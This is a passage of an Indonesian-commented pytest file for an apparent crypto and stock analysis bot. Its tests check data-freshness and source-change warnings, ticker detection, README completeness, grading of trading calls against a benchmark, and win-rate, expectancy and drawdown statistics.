    from backtest import _PANDUAN_STATIS
    for nama in ("wajib_dibaca", "tindakan", "satuan", "peringatan_cakupan",
                 "peringatan_kesegaran", "peringatan_metode", "batas_wajib_disebut"):
        assert nama not in _PANDUAN_STATIS, nama
    for berkas, harus in (("kejutan.py", ("wajib_dibaca", "tindakan")),
                          ("proyeksi.py", ("wajib_dibaca", "peringatan_metode")),
                          ("jadwal.py", ("satuan",)),
                          ("etf.py", ("peringatan_kesegaran",))):
        teks = open(os.path.join(AKAR, "cloud", berkas), encoding="utf-8").read()
        for h in harus:
            assert f'"{h}"' in teks, f"{berkas} tidak memakai {h}"


def test_aturan_urutan_level_ada_di_seed():
    """Dipindah ke seed karena field aslinya memang dibuang --ringkas."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "HARUS melewatinya dulu" in teks


def test_jadwal_tidak_membantah_studi_kejutan():
    """Brief yang sama memuat studi kejutan NFP DAN FOMC.

    jadwal.py pernah mengirim "reaksi menurut ARAH KEJUTAN tidak bisa diukur untuk NFP,
    PPI, maupun FOMC" ke setiap brief forex dan saham — perintah yang membantah data yang
    sedang dipegang model. Prompt yang berkontradiksi menghasilkan perilaku acak.
    """
    teks = open(os.path.join(AKAR, "cloud", "jadwal.py"), encoding="utf-8").read()
    # Hanya baris yang benar-benar dicetak (bukan komentar) yang dipermasalahkan.
    kode = "\n".join(b for b in teks.split("\n")
                   if not b.strip().startswith("#"))
    for klaim in ("tidak bisa diukur untuk NFP", "TIDAK BISA dibuat untuk NFP",
                  "TIDAK ADA konsensus historis di sumber gratis mana pun"):
        assert klaim not in kode, f"klaim usang masih dikirim: {klaim}"


def test_pesan_bersama_tidak_menyebut_satu_sumber():
    """wajib_dibaca dipakai tiga sumber sekaligus.

    Menyebut "kejutan diukur terhadap model Cleveland Fed" di dalamnya membuat kalimat itu
    SALAH saat sumbernya konsensus pasar SoSoValue atau seri SF Fed — dan itu pernah
    terkirim ke produksi.
    """
    teks = open(os.path.join(AKAR, "cloud", "kejutan.py"), encoding="utf-8").read()
    awal = teks.index('hasil["wajib_dibaca"]')
    blok = teks[awal:awal + 900]
    for sumber in ("Cleveland Fed", "SoSoValue", "SF Fed", "Bauer"):
        assert sumber not in blok, f"pesan bersama menyebut sumber spesifik: {sumber}"


def test_seed_tidak_menyamakan_nfp_dengan_yang_nihil():
    """NFP PUNYA temuan yang bertahan (hari rilis), jadi tidak boleh dipakai sebagai
    contoh 'tidak ada apa-apa' di aturan lain pada berkas yang sama."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "perlakukan seperti NFP/PPI/FOMC" not in teks
    assert "NFP justru PUNYA temuan yang bertahan" in teks


def test_cadangan_nowcast_dipakai_saat_riwayat_hilang(tmp_path, monkeypatch, capsys):
    """Hilangnya satu berkas TIDAK boleh menghapus bagian CPI dari brief.

    Komentar di bot_oneshot.py menjanjikan Cleveland Fed sebagai cadangan, tapi tidak ada
    yang mengimplementasikannya: kejutan.py hanya mengembalikan tidak_tersedia dan bagian
    itu lenyap tanpa pengganti — padahal nowcast masih ada dan tidak butuh kunci.
    """
    monkeypatch.setattr(_kejutan, "SOSO_PATH", str(tmp_path / "tidak-ada.json"))
    data, _, err = _kejutan.deret_soso("CPI")
    assert data is None and err, "berkas hilang harus melapor error, bukan diam"
    # Sumber cadangan memang tersedia untuk indikator ini.
    assert "CPI" in _kejutan.INDIKATOR


def test_pergantian_sumber_diberitahukan():
    """Arah efek CPI BERBEDA antar sumber, jadi pergantian diam-diam itu menyesatkan."""
    teks = open(os.path.join(AKAR, "cloud", "kejutan.py"), encoding="utf-8").read()
    assert "cadangan_dipakai" in teks
    i = teks.index('keluar["cadangan_dipakai"]')
    blok = teks[i:i + 500]
    assert "arah efeknya bisa" in blok, "pergantian sumber harus menyebut risikonya"


def test_riwayat_basi_ditandai(tmp_path, monkeypatch):
    """Kalau penyegaran mingguan mati diam-diam, studi jalan terus dengan data beku.

    Tanpa penanda umur, rilis baru hilang tanpa jejak dan angkanya tetap terlihat rapi —
    kelas bug paling berbahaya di sistem ini.
    """
    from datetime import datetime, timedelta, timezone as tz
    berkas = tmp_path / "riwayat.json"
    tua = (datetime.now(tz.utc) - timedelta(days=30)).strftime("%Y-%m-%d %H:%M")
    berkas.write_text(json.dumps({
        "ditarik_utc": tua,
        "acara": {"NFP": {"nama": "Nonfarm Payrolls", "data": [
            {"date": "2026-01-09", "actual": "100", "forecast": "80", "previous": "50"}]}},
    }), encoding="utf-8")
    monkeypatch.setattr(_kejutan, "SOSO_PATH", str(berkas))
    data, _, err = _kejutan.deret_soso("NFP")
    assert err is None
    assert data["umur_data_hari"] == 30
    assert "peringatan_kesegaran" in data
    assert "MINGGUAN" in data["peringatan_kesegaran"]


def test_peringatan_kesegaran_sampai_ke_keluaran():
    """Peringatan yang dihitung lalu tidak disalin ke keluaran sama saja dengan tidak ada."""
    teks = open(os.path.join(AKAR, "cloud", "kejutan.py"), encoding="utf-8").read()
    i = teks.index("def main_soso")
    blok = teks[i:i + 2000]
    assert 'keluar["umur_data_hari"]' in blok
    assert 'peringatan_kesegaran' in blok


@pytest.mark.parametrize("gerak,arus,harus", [
    (8.0, -200e6, "distribusi"),
    (-8.0, 200e6, "akumulasi"),
    (0.4, -200e6, "menyamping"),
    (-0.8, -200e6, "menyamping"),
    (8.0, 200e6, "sejalan"),
    (-8.0, -200e6, "sejalan"),
])
def test_label_divergensi_etf(monkeypatch, gerak, arus, harus):
    """Harga DATAR bukan berarti sejalan.

    Versi sebelumnya melabeli "harga dan arus SEJALAN, konfirmasi biasa" untuk harga
    +0,4% dengan arus keluar $4 miliar. Itu pernyataan yang keliru, dan justru menghapus
    keadaan paling menarik: harga bertahan padahal uang institusi keluar besar-besaran.
    """
    import sosovalue
    baris = [{"date": f"2026-{i // 28 + 1:02d}-{i % 28 + 1:02d}", "totalNetInflow": arus,
              "totalNetAssets": 1e10, "cumNetInflow": 1e9} for i in range(60)]
    monkeypatch.setattr(sosovalue, "historis_etf", lambda j="us-btc-spot": (baris, None))
    monkeypatch.setattr(_etf, "_gerak_harga", lambda s, n: gerak)
    pola = _etf.analisa("BTC")["divergensi_20_hari"]["pola"].lower()
    assert harus in pola, pola


def test_divergensi_datar_tidak_mengaku_konfirmasi(monkeypatch):
    """Kata 'konfirmasi biasa' tidak boleh muncul saat harga menyamping."""
    import sosovalue
    baris = [{"date": f"2026-{i // 28 + 1:02d}-{i % 28 + 1:02d}",
              "totalNetInflow": -200e6, "totalNetAssets": 1e10,
              "cumNetInflow": 1e9} for i in range(60)]
    monkeypatch.setattr(sosovalue, "historis_etf", lambda j="us-btc-spot": (baris, None))
    monkeypatch.setattr(_etf, "_gerak_harga", lambda s, n: 0.4)
    pola = _etf.analisa("BTC")["divergensi_20_hari"]["pola"]
    assert "Konfirmasi biasa" not in pola
    assert "BUKAN konfirmasi" in pola


# ------------------------------------------------------------------------ README
def _readme():
    return open(os.path.join(AKAR, "README.md"), encoding="utf-8").read()


def test_readme_semua_tautan_lokal_ada():
    """Tautan mati di README menyesatkan orang yang baru membaca repo ini."""
    import re as _re
    tautan = {t for t in _re.findall(r"\]\((?!https?://)([^)#]+)\)", _readme())}
    hilang = sorted(t for t in tautan if not os.path.exists(os.path.join(AKAR, t)))
    assert not hilang, f"tautan README menunjuk berkas yang tidak ada: {hilang}"


def test_readme_menyebut_setiap_modul():
    """Modul yang tidak tercatat di README praktis tidak diketahui siapa pun.

    Repo ini tumbuh cepat; tanpa penjaga, README selalu tertinggal beberapa modul.
    """
    teks = _readme()
    modul = [f for f in os.listdir(os.path.join(AKAR, "cloud")) if f.endswith(".py")]
    hilang = sorted(m for m in modul if m not in teks)
    assert not hilang, f"modul belum dicatat di README: {hilang}"


def test_readme_menyebut_setiap_workflow():
    teks = _readme()
    alur = [f for f in os.listdir(os.path.join(AKAR, ".github", "workflows"))
            if f.endswith(".yml")]
    hilang = sorted(a for a in alur if a not in teks)
    assert not hilang, f"workflow belum dicatat di README: {hilang}"


def test_readme_tidak_memuat_klaim_yang_sudah_gugur():
    """Klaim usang di README adalah versi dokumen dari bug yang ditemukan sapuan 16.

    Ketiganya pernah benar dan sekarang tidak: cron sudah dibuang demi webhook, mode
    ngobrol sudah punya ingatan percakapan, dan bot bukan lagi khusus koin.
    """
    teks = _readme()
    for klaim in ("cron tiap 5 menit",
                  "sesuai jadwal cron per-5-menit",
                  "Mode ngobrol bersifat single-turn",
                  'cron: "*/5 * * * *"'):
        assert klaim not in teks, f"klaim usang masih ada di README: {klaim}"


def test_readme_mencantumkan_semua_secret_yang_dipakai():
    """Secret yang dipakai workflow tapi tak terdokumentasi = orang tidak tahu harus mengisi."""
    import re as _re
    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                encoding="utf-8").read()
    dipakai = set(_re.findall(r"secrets\.([A-Z_]+)", alur))
    teks = _readme()
    hilang = sorted(s for s in dipakai if s not in teks)
    assert not hilang, f"secret dipakai bot.yml tapi tidak ada di README: {hilang}"


# --------------------------------------------------------------- perbandingan aset
import banding as _banding  # noqa: E402


@pytest.mark.parametrize("pesan,harap", [
    ("bandingkan btc dan eth", ["BTC", "ETH"]),
    ("bandingkan nvda dan amd", ["AMD", "NVDA"]),
    ("perbandingan sol vs avax", ["AVAX", "SOL"]),
    ("bandingkan solana dan ethereum", ["ETH", "SOL"]),
    ("bagusan mana sol atau eth", ["ETH", "SOL"]),
])
def test_deteksi_perbandingan(pesan, harap):
    """Saham dulu tidak terdeteksi sama sekali, dan 'mana' terbaca sebagai koin MANA."""
    assert sorted(bot._semua_aset(pesan)) == harap


@pytest.mark.parametrize("pesan,harap", [
    ("harga btc berapa sekarang", ("crypto", "BTC")),
    ("prospek eth minggu ini", ("crypto", "ETH")),
    ("analisa solana", ("crypto", "SOL")),
])
def test_potongan_kata_bukan_ticker(pesan, harap):
    """Peta SEK berisi 10 ribu ticker pendek; mencocokkan POTONGAN kata pasti salah.

    Regex kata di _semua_aset dibuat tanpa batas kata, jadi "sekarang" terpotong jadi
    "sekara"+"ng" — dan NG adalah ticker sah. Akibatnya pertanyaan SATU koin terbaca dua
    aset, brief-nya batal dikumpulkan, dan jawabannya kehilangan seluruh datanya.
    """
    assert bot.aset_dari_pesan(pesan) == harap
    assert len(bot._semua_aset(pesan)) == 1


def test_jenis_banding():
    assert bot.jenis_banding(["BTC", "ETH"]) == "crypto"
    assert bot.jenis_banding(["NVDA", "AMD"]) == "pasar"
    assert bot.jenis_banding(["BTC", "NVDA"]) == "pasar"


def test_banding_baris_setara_untuk_semua_aset():
    """Perbandingan hanya sah kalau tiap aset diukur dengan cara yang sama.

    Aset yang gagal diambil TIDAK boleh hilang dari daftar — kolomnya harus tetap ada
    dengan penanda tidak tersedia, supaya tabelnya tidak diam-diam kehilangan satu aset.
    """
    hasil = _banding.banding(["ZZZZTIDAKADA", "YYYYTIDAKADA"], False, 60)
    assert len(hasil["aset"]) == 2
    assert all("tidak_tersedia" in b for b in hasil["aset"])
    assert hasil.get("gagal_diambil") == ["ZZZZTIDAKADA", "YYYYTIDAKADA"]


def test_banding_membatasi_jumlah_aset():
    """Tabel dengan tujuh kolom tidak terbaca di Telegram, dan briefnya membengkak."""
    hasil = _banding.banding(["A", "B", "C", "D", "E", "F"], False, 60)
    assert len(hasil["aset"]) == _banding.MAKS_ASET


def test_seed_perbandingan_mewajibkan_tabel():
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "chat.md"),
                         encoding="utf-8").read().split())
    assert "PERBANDINGAN ANTAR-ASET — SAJIKAN SEBAGAI TABEL" in teks
    assert "| Perbandingan | BTC | ETH |" in teks
    assert "diisi `tidak tersedia`" in teks
    assert "PADA DIMENSI APA" in teks


def test_brief_perbandingan_dikumpulkan_kode():
    """Tanpa cabang ini, tabel perbandingan diisi dari pencarian web — bukan dari kode."""
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    assert "def data_banding" in sumber
    assert "aset_banding = sorted(bot._semua_aset(text))" in sumber or            "aset_banding = sorted(_semua_aset(text))" in sumber
    assert "cloud/banding.py" in sumber


@pytest.mark.parametrize("pesan", [
    "rsi eth di daily berapa?",          # RSI = ticker Rush Street Interactive
    "apa dampaknya ke harga gold?",      # GOLD = ticker Barrick Gold
    "harga btc berapa sekarang",         # "sekaraNG" -> NG = Northrop Grumman
])
def test_kosakata_pasar_tidak_jadi_ticker_saham(pesan):
    """Peta SEC berisi 10.398 ticker pendek — mencocokkannya ke kalimat Indonesia bebas
    SELALU menemukan aset palsu, dan daftar pengecualian tidak akan pernah selesai.

    Jalur SEC karena itu hanya dibuka saat konteksnya menuntut: ada niat membandingkan,
    kata "saham" disebut, atau tickernya ditulis kapital. Ketiga pesan ini tidak memenuhi
    satu pun, jadi hanya boleh menghasilkan SATU aset.
    """
    assert len(bot._semua_aset(pesan)) == 1


def test_ticker_kapital_tetap_dikenali():
    """Orang sering menulis ticker saham dengan huruf kapital tanpa kata 'saham'."""
    assert "NVDA" in bot._semua_aset("gimana prospek NVDA tahun ini")


def test_niat_banding_membuka_ticker_saham():
    assert sorted(bot._semua_aset("bandingkan nvda dan amd")) == ["AMD", "NVDA"]
    assert sorted(bot._semua_aset("bandingkan saham nvda dan amd")) == ["AMD", "NVDA"]


def test_penjelasan_lubang_ditulis_sekali():
    """Kalimat 132 karakter yang sama sempat diulang ~38 kali dalam satu keluaran.

    Penandanya memang harus per-titik (maknanya per-titik), tapi PENJELASANNYA cukup
    sekali. Ini bentuk pemborosan yang paling murah diperbaiki: nol kehilangan informasi.
    """
    teks = open(os.path.join(AKAR, "cloud", "stockfund.py"), encoding="utf-8").read()
    assert 'catatan = f"lubang {selisih} hari"' in teks
    assert "arti_lubang" in teks
    # Kalimat panjangnya tidak boleh kembali ke jalur per-titik.
    i = teks.index("def deret(")
    blok = teks[i:i + 2000]
    assert "kemungkinan kuartal itu" not in blok, "penjelasan panjang kembali ke per-titik"


def test_stockfund_deret_berbentuk_kolom():
    """Nama kolom ditulis sekali, bukan diulang di ~117 titik.

    Bentuk internalnya sengaja tetap dict — ada 25 tempat di stockfund.py yang membaca
    titik lewat nama kolom, dan mengubah semuanya cuma mengundang bug halus demi
    penghematan yang bisa didapat tanpa risiko itu. Transformasinya di serialisasi.
    """
    import stockfund
    data = {"revenue": {"kuartalan": [
        {"periode": "2026-01-01", "nilai": 100, "perubahan_persen": 5.0, "form": "10-Q"},
        {"periode": "2026-04-01", "nilai": 110, "perubahan_persen": None,
         "form": "10-Q", "catatan": "lubang 182 hari"}]}}
    hasil = stockfund.ke_kolom(data)["revenue"]["kuartalan"]
    assert hasil[0] == ["2026-01-01", 100, 5.0, "10-Q", None]
    assert hasil[1] == ["2026-04-01", 110, None, "10-Q", "lubang 182 hari"]
    assert stockfund.KOLOM_METRIK == ["periode", "nilai", "perubahan_persen", "form",
                                      "catatan"]


def test_prompt_menjelaskan_bentuk_kolom():
    """Model harus tahu urutan kolomnya, kalau tidak array itu tak terbaca."""
    for berkas in ("analisa_pasar.md", "chat.md"):
        teks = open(os.path.join(AKAR, "cloud", "prompts", berkas), encoding="utf-8").read()
        assert "metrik_kolom" in teks, f"{berkas} belum menjelaskan bentuk kolom"


def test_seed_crypto_menolak_pinjam_angka_makro():
    """Studi rilis dibuang dari crypto — lubangnya tidak boleh diisi karangan."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "TIDAK ADA STUDI RILIS MAKRO DI DAFTAR INI" in teks
    assert "JANGAN meminjam angka dari emas atau saham" in teks


def test_uji_luar_sampel_ada_di_keluaran():
    """Uji rezim memotong data yang SAMA yang melahirkan temuannya — itu belum menjawab
    apakah efeknya bertahan pada data yang belum pernah dilihat.

    Diukur langsung: ketiga temuan di repo ini menyusut tajam di paruh kedua (FOMC H+1
    -1,76 -> -0,09). Tanpa uji ini, besaran yang dikutip selalu optimistis.
    """
    catatan = []
    for i in range(60):
        tahun = 2014 + i // 30
        # Paruh awal efeknya besar, paruh akhir mengecil — pola overfitting yang khas.
        besar = -2.0 if i < 30 else -0.1
        catatan.append({"tanggal": f"{tahun}-{i % 12 + 1:02d}-10", "kejutan_pp": 1.0,
                        "aktual": None, "ret": {0: besar, 1: besar, 5: besar}})
        catatan.append({"tanggal": f"{tahun}-{i % 12 + 1:02d}-11", "kejutan_pp": -1.0,
                        "aktual": None, "ret": {0: 0.0, 1: 0.0, 5: 0.0}})
    hasil = _kejutan.reaksi_per_rezim("X", [], False, catatan=catatan,
                                      meta={"simbol": "X", "jendela_harga": "-"})
    luar = hasil.get("uji_luar_sampel")
    assert luar, "uji luar sampel tidak ada di keluaran"
    h1 = luar["per_horizon"]["H+1"]
    assert h1["menyusut"] is True
    assert abs(h1["paruh_akhir"]) < abs(h1["paruh_awal"])


def test_seed_mencatat_penyusutan_luar_sampel():
    """Angka -1,21% yang sempat kutulis sebagai 'jauh di atas derau' ternyata didominasi
    paruh lama. Koreksinya harus tertulis, bukan hanya diketahui saat pengujian."""
    teks = " ".join(open(os.path.join(AKAR, "cloud", "prompts", "peran", "prediktor.md"),
                         encoding="utf-8").read().split())
    assert "PENYUSUTAN DI LUAR SAMPEL" in teks
    assert "-0,09%" in teks
    assert "menyusut 61%" in teks


# ------------------------------------------------------------ peta sektor / narasi
import kategori as _kategori  # noqa: E402


def test_kategori_menyaring_mcap_mungil():
    """Kategori bermarket cap mungil bergerak liar karena satu transaksi.

    Tanpa saringan, peringkat teratas selalu diisi sektor berisi dua koin tak likuid —
    dan itulah yang akan dikira 'narasi yang sedang bergerak'.
    """
    assert _kategori.MCAP_MINIMUM >= 100_000_000
    assert _kategori.VOLUME_MINIMUM >= 1_000_000


def test_prompt_tidak_lagi_menyuruh_cryptocategories():
    """Endpoint itu 403 di paket gratis; menyuruh memakainya = menyuruh gagal.

    Bot sendiri sudah melaporkan keterbatasan ini ke user, lalu menyusun peta narasi
    manual dari top-150 — cakupan sempit, dan sektor kecil tak pernah terlihat.
    """
    narasi = open(os.path.join(AKAR, "cloud", "prompts", "narasi.md"),
                  encoding="utf-8").read()
    assert "cloud/kategori.py" in narasi
    # Satu-satunya penyebutan yang boleh tersisa adalah larangan memakainya.
    for baris in narasi.splitlines():
        if "cryptoCategories" in baris:
            assert "TIDAK dipakai" in baris, baris
    sumber = open(os.path.join(AKAR, "cloud", "prompts", "analisa_sumber.md"),
                  encoding="utf-8").read()
    for baris in sumber.splitlines():
        if "cryptoCategories" in baris:
            assert "JANGAN" in baris, baris


def test_kategori_mewajibkan_baca_7_dan_30_hari():
    """Koin naik 7 hari tapi turun 30 hari itu pantulan di dalam tren turun, bukan narasi
    baru — pembedaan yang paling mudah terlewat saat screening."""
    teks = open(os.path.join(AKAR, "cloud", "kategori.py"), encoding="utf-8").read()
    assert "Bandingkan ubah_7h dan ubah_30h" in teks
    assert "dari_ath_persen" in teks


# ------------------------------------------------- alpha & penilaian ulang rapor
def test_tolok_ukur_tidak_membandingkan_aset_dengan_dirinya():
    """BTC vs BTC selalu menghasilkan alpha nol — angka yang terlihat sah tapi kosong."""
    assert rapor._tolok_ukur("SOL", "crypto") == "BTC"
    assert rapor._tolok_ukur("BTC", "crypto") is None
    assert rapor._tolok_ukur("NVDA", "saham") == "SPY"
    # Emas & forex sengaja tanpa tolok ukur: tidak ada indeks yang jelas jadi "pasarnya".
    assert rapor._tolok_ukur("GC=F", "forex") is None


def test_panggilan_terbuka_bisa_dinilai_ULANG():
    """Bug nyata: penyaring memakai status "TERBUKA", padahal nilai_satu mengubahnya jadi
    "MASIH_TERBUKA" begitu dinilai sekali.

    Akibatnya tiap panggilan dinilai TEPAT SEKALI lalu beku selamanya — yang belakangan
    menyentuh target atau invalidasi tidak pernah tercatat, dan rapor mingguan berjalan
    tanpa memperbarui apa pun. Saat ditemukan: 0 dari 11 panggilan masih bisa dinilai.
    """
    assert "MASIH_TERBUKA" not in rapor.STATUS_FINAL
    assert set(rapor.STATUS_FINAL) == {"TARGET_KENA", "INVALID_KENA"}
    sumber = open(os.path.join(AKAR, "cloud", "rapor.py"), encoding="utf-8").read()
    assert 'e.get("status") == "TERBUKA"' not in sumber, (
        "penyaring lama membekukan panggilan setelah penilaian pertama")


def test_menghindar_dinilai_dari_alpha_bukan_return_mentah():
    """Menghindari koin yang naik 5% saat pasar naik 20% adalah saran yang BENAR.

    Aturan lama (return mentah < 0) menghitungnya SALAH.
    """
    e = {"bias": "HINDARI", "return_30h_persen": 5.0, "alpha_30h_persen": -15.0}
    assert rapor._benar(e) is True
    # Tanpa alpha, kembali ke aturan lama dan itu memang batasnya.
    assert rapor._benar({"bias": "HINDARI", "return_30h_persen": 5.0}) is False


def test_alpha_tidak_pernah_diam():
    """Kalau tolok ukurnya ada tapi tidak terukur, itu harus DIKATAKAN — bukan hilang."""
    berkas = os.path.join(AKAR, "cloud", "data", "rapor.jsonl")
    if not os.path.exists(berkas):
        pytest.skip("belum ada panggilan tercatat")
    with open(berkas, encoding="utf-8") as f:
        entri = [json.loads(b) for b in f if b.strip()]
    # Entri yang BELUM pernah dinilai (dinilai_utc kosong) memang belum punya alpha
    # maupun alasannya — itu bukan kebisuan, itu antrean. Yang diuji adalah entri yang
    # sudah melewati penilaian.
    diam = [e for e in entri
            if e.get("status") not in rapor.STATUS_FINAL
            and e.get("dinilai_utc")
            and not e.get("tolok_ukur") and not e.get("alpha_tidak_tersedia")
            and not e.get("catatan_penilaian")]
    assert not diam, f"panggilan tidak melaporkan alpha maupun alasannya: {diam[:2]}"


def test_rapor_menandai_menang_tapi_alpha_negatif():
    """Menang 70% saat pasar naik terus bukan prestasi — itu harus dinyatakan."""
    sumber = open(os.path.join(AKAR, "cloud", "rapor.py"), encoding="utf-8").read()
    assert "peringatan_alpha" in sumber
    assert "mengikuti pasar naik, bukan" in sumber


# --------------------------------------------------- nama proyek -> ticker resmi
def test_resolusi_ticker_konservatif(monkeypatch):
    """Menukar aset diam-diam jauh lebih berbahaya daripada tidak menukar.

    Hasil tanpa peringkat market cap = koin obskur; jangan ditebak. Masukan ngawur harus
    mengembalikan None supaya masukan asli tetap dipakai apa adanya.
    """
    import indicators
    balasan = {"coins": [
        {"symbol": "HYPE", "id": "hyperliquid", "name": "Hyperliquid",
         "market_cap_rank": 10},
        {"symbol": "CZ", "id": "cz-on-hyperliquid", "name": "CZ", "market_cap_rank": 4801},
    ]}
    monkeypatch.setattr(indicators, "http_json", lambda u: balasan)
    assert indicators.resolve_ticker("hyperliquid") == ("HYPE", "hyperliquid", "Hyperliquid")
    assert indicators.resolve_ticker("HYPE") == ("HYPE", "hyperliquid", "Hyperliquid")

    # Tanpa peringkat -> tidak dipakai.
    monkeypatch.setattr(indicators, "http_json",
                        lambda u: {"coins": [{"symbol": "ZZZ", "id": "zzz", "name": "Zzz",
                                              "market_cap_rank": None}]})
    assert indicators.resolve_ticker("zzz") == (None, None, None)

    # Tidak ada hasil sama sekali.
    monkeypatch.setattr(indicators, "http_json", lambda u: {"coins": []})
    assert indicators.resolve_ticker("koinngawur") == (None, None, None)


def test_normalisasi_nama_diberitahukan():
    """User bertanya "hyperliquid" lalu menerima data HYPE — penukaran itu harus disebut.

    Bug nyata: nama proyek diteruskan apa adanya ke SELURUH script. Harga tetap jalan
    (CoinGecko mengenali namanya) tapi DefiLlama membalas "Protokol untuk HYPERLIQUID
    tidak ditemukan", kepemilikan gagal, berita gagal — balasannya jadi daftar panjang
    "tidak tersedia" padahal dengan HYPE protokolnya ketemu beserta TVL $6,2 miliar.
    """
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = sumber[sumber.index("def data_mentah_crypto"):sumber.index("def jenis_banding")]
    assert "resolve_ticker" in blok, "normalisasi ticker tidak dipasang di jalur crypto"
    assert "NAMA DINORMALKAN" in blok, "penukaran nama tidak diberitahukan ke model"
    # Normalisasi harus terjadi SEBELUM daftar tugas dibangun, bukan sesudah.
    assert blok.index("resolve_ticker") < blok.index("cloud/indicators.py")


def test_data_koin_menghitung_rasio_pasokan(monkeypatch):
    """Tanpa mcap, SEMUA rasio valuasi mati: MC/TVL, P/S, P/F, FDV/MC, volume/mcap.

    FDV/MC 4,49 dengan hanya 23% beredar bukan angka hiasan — itu tekanan jual terjadwal,
    dan justru fakta fundamental yang bisa mengubah kesimpulan.
    """
    balasan = [{"id": "hyperliquid", "symbol": "hype", "current_price": 73.1,
                "market_cap": 16_240_355_174, "market_cap_rank": 10,
                "fully_diluted_valuation": 72_996_142_007,
                "total_volume": 1_684_000_000,
                "circulating_supply": 222_445_714.0, "total_supply": 955_307_079.0,
                "max_supply": 1_000_000_000.0, "ath_change_percentage": -4.86}]
    monkeypatch.setattr(_kategori, "ambil", lambda j, p=None: (balasan, False, None))
    d = _kategori.data_koin("hyperliquid")
    assert d["simbol"] == "HYPE"
    assert d["mcap_usd"] == 16_240_355_174
    assert d["fdv_per_mcap"] == 4.49
    assert d["beredar_per_total_persen"] == 23.3
    assert d["volume_per_mcap"] == round(1_684_000_000 / 16_240_355_174, 4)
    assert "tekanan jual terjadwal" in d["wajib_dibaca"]


def test_mcap_dioper_ke_fundamentals():
    """fundamentals.py sudah bisa menghitung MC/TVL, P/S, P/F dan menerima --mcap, tapi
    tidak pernah diberi angkanya — DefiLlama sering mengembalikan mcap kosong karena
    melekat pada token induk, jadi rasionya keluar n/a terus."""
    sumber = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = sumber[sumber.index("def data_mentah_crypto"):sumber.index("def jenis_banding")]
    assert '"--mcap"' in blok, "mcap tidak dioper ke fundamentals.py"
    assert "data_koin" in blok, "mcap tidak diambil dari CoinGecko"
    assert "DATA PASAR KOIN" in blok, "data pasar koin tidak masuk brief"
    # Harus diambil SEBELUM daftar tugas dibangun, kalau tidak mcap-nya belum ada.
    assert blok.index("data_koin") < blok.index('"cloud/fundamentals.py"')


def test_data_koin_melapor_saat_gagal(monkeypatch):
    """Kalau mcap gagal diambil, rasionya ikut kosong — dan itu harus terbaca sebagai data
    hilang, BUKAN sebagai valuasi murah."""
    monkeypatch.setattr(_kategori, "ambil", lambda j, p=None: (None, False, "HTTP 429"))
    d = _kategori.data_koin("hyperliquid")
    assert "tidak_tersedia" in d


# ------------------------------------------------- statistik jejak rekam (nautilus_trader)

import statistik as _stat                                                   # noqa: E402
import rapor as _rapor                                                      # noqa: E402


def test_menang_sering_tapi_tetap_merugi():
    """Perangkap yang tidak bisa dilihat tingkat menang: benar 75%, tetap rugi.

    Ini bukan kasus karangan — ini persis pola panggilan yang tercatat di rapor.jsonl:
    target +1,9% dengan invalidasi -30%. Rapor lama menyebutnya 'menang 75%' dan berhenti
    di situ, sehingga pola yang menghabiskan modal terbaca sebagai keahlian.
    """
    hasil = [1.9, 1.9, 1.9, -30.7]
    r = _stat.ringkas(hasil)
    assert r["menang_persen"] == 75.0
    assert r["ekspektansi_persen"] < 0, "ekspektansi harus negatif meski menang 75%"
    assert r["faktor_untung"] < 1


def test_nol_adalah_impas_bukan_menang():
    """Mengikuti nautilus: nol tidak menambah kemenangan dan tidak menambah kekalahan.

    Kalau nol dihitung menang, tingkat menang bisa digelembungkan hanya dengan panggilan
    yang tidak menghasilkan apa-apa."""
    r = _stat.ringkas([0.0, 0.0, 5.0, -5.0])
    assert r["menang"] == 1 and r["kalah"] == 1 and r["impas"] == 2
    assert r["menang_persen"] == 50.0


def test_faktor_untung_tanpa_kekalahan_bukan_tak_terhingga():
    """Rangkaian menang tanpa satu pun kalah belum membuktikan apa pun.

    Mengembalikan tak terhingga (atau angka besar) akan membuat rapor terbaca seperti
    strategi sempurna padahal besar kerugiannya memang belum pernah teruji."""
    assert _stat.faktor_untung([1.0, 2.0, 3.0]) is None
    assert _stat.ringkas([]) ["ekspektansi_persen"] is None


def test_penurunan_maksimum_menumpuk_berurutan():
    """Tiga kekalahan beruntun lebih dalam daripada kekalahan terbesarnya sendiri."""
    d = _stat.penurunan_maksimum([-10.0, -10.0, -10.0])
    assert d < -27 and d > -28          # 0,9^3 = 0,729 -> -27,1%
    assert _stat.penurunan_maksimum([5.0, 5.0]) == 0.0


def test_imbalan_risiko_dan_ambang_impas():
    """Angka PUMP yang sebenarnya: mempertaruhkan 30,7% untuk mengejar 2,1%."""
    rr = _stat.imbalan_risiko(0.002683, [0.00274], 0.00186)
    assert rr["rasio_imbalan_risiko"] == 0.07
    # Diterjemahkan jadi kalimat yang bisa diuji: harus benar 93,5% kali hanya untuk impas.
    assert _stat.perlu_benar_persen(rr["rasio_imbalan_risiko"]) > 93
    # Level tidak lengkap adalah keadaan SAH, bukan kegagalan — jangan melempar.
    assert _stat.imbalan_risiko(100, [], 90) is None
    assert _stat.imbalan_risiko(None, [110], 90) is None
    assert _stat.imbalan_risiko(100, [110], 100) is None      # risiko nol, bukan bagi-nol


def test_catat_menyimpan_rasio_imbalan_risiko(tmp_path, monkeypatch):
    """Rasio dihitung SAAT panggilan dibuat, bukan saat dinilai.

    Kalau ditunda sampai penilaian, panggilan yang tak pernah selesai tak pernah
    terperiksa — padahal di situlah level buruk paling sering bersembunyi."""
    monkeypatch.setattr(_rapor, "RAPOR_PATH", str(tmp_path / "r.jsonl"))
    balasan = ("BIAS: TAHAN\nSKOR: 55\nHarga $100\nInvalidasi $70\nTarget: 105")
    rid = _rapor.catat(balasan, "UJI", "crypto")
    assert rid
    e = json.loads(open(str(tmp_path / "r.jsonl"), encoding="utf-8").read().strip())
